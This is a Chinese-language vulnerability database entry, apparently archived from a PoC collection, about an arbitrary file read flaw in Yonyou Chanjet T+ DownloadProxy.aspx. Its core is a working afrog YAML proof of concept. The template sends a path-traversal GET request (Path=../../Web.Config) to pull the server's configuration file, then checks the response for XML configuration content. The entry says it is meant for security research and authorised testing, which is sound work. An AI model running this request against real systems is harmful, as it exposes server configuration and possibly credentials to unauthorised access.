---
title: 'yonyou-chanjet-tplus-read-file: 用友 畅捷通T+ DownloadProxy.aspx 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友 畅捷通T+
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-tplus-read-file.yaml
biupoc_url: https://poc.biu.life/ti/UpwmxiyFZplKN8TMLsvZZ5QGcehoQgtjAqSlfUJuVZMWlpaO0vRdYhFRW-qaIkVPQA7M-OVCsquc5s32Xd9o4z6ERcTo0y9S8Zmwe8hjrqbSvA5PSBijmeRYhOFoQvr6nEAC79Aaa-BGS1AvCPnZQsiCKxEb0wcs6A
references:
- https://www.cnblogs.com/pursue-security/p/17684714.html
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20DownloadProxy.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/kailing0220/-T-
- https://www.cnblogs.com/white-hat/p/16712627.html
- https://blog.csdn.net/qq_34780861/article/details/137463828
- https://cn-sec.com/archives/1911698.html
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9ATPlus-DownloadProxy.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/646157927
- https://cn-sec.com/archives/1844974.html
- https://stack.chaitin.com/poc/detail/829
---

# yonyou-chanjet-tplus-read-file: 用友 畅捷通T+ DownloadProxy.aspx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UpwmxiyFZplKN8TMLsvZZ5QGcehoQgtjAqSlfUJuVZMWlpaO0vRdYhFRW-qaIkVPQA7M-OVCsquc5s32Xd9o4z6ERcTo0y9S8Zmwe8hjrqbSvA5PSBijmeRYhOFoQvr6nEAC79Aaa-BGS1AvCPnZQsiCKxEb0wcs6A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友 畅捷通T+
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 畅捷通T+ DownloadProxy.aspx文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器上的敏感文件app="畅捷通-TPlus"

## PoC

```yaml
id: yonyou-chanjet-tplus-read-file

info:
  name: 用友 畅捷通T+ DownloadProxy.aspx 任意文件读取漏洞
  author: 123456
  severity: critical
  description: |
    用友 畅捷通T+ DownloadProxy.aspx文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器上的敏感文件
    app="畅捷通-TPlus"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20DownloadProxy.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /tplus/SM/DTS/DownloadProxy.aspx?preload=1&Path=../../Web.Config
    expression: response.status == 200 && response.body.bcontains(b'<?xml') && response.body.bcontains(b'<configuration>')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-chanjet-tplus-read-file-用友-畅捷通t-downloadproxy-aspx-任意文件读取漏洞.yaml`](../../pocs/2025/2025_yonyou-chanjet-tplus-read-file-用友-畅捷通t-downloadproxy-aspx-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-chanjet-tplus-read-file.yaml
- https://www.cnblogs.com/pursue-security/p/17684714.html
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20DownloadProxy.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/kailing0220/-T-
- https://www.cnblogs.com/white-hat/p/16712627.html
- https://blog.csdn.net/qq_34780861/article/details/137463828
- https://cn-sec.com/archives/1911698.html
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%95%85%E6%8D%B7%E9%80%9ATPlus-DownloadProxy.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/646157927
- https://cn-sec.com/archives/1844974.html
- https://stack.chaitin.com/poc/detail/829
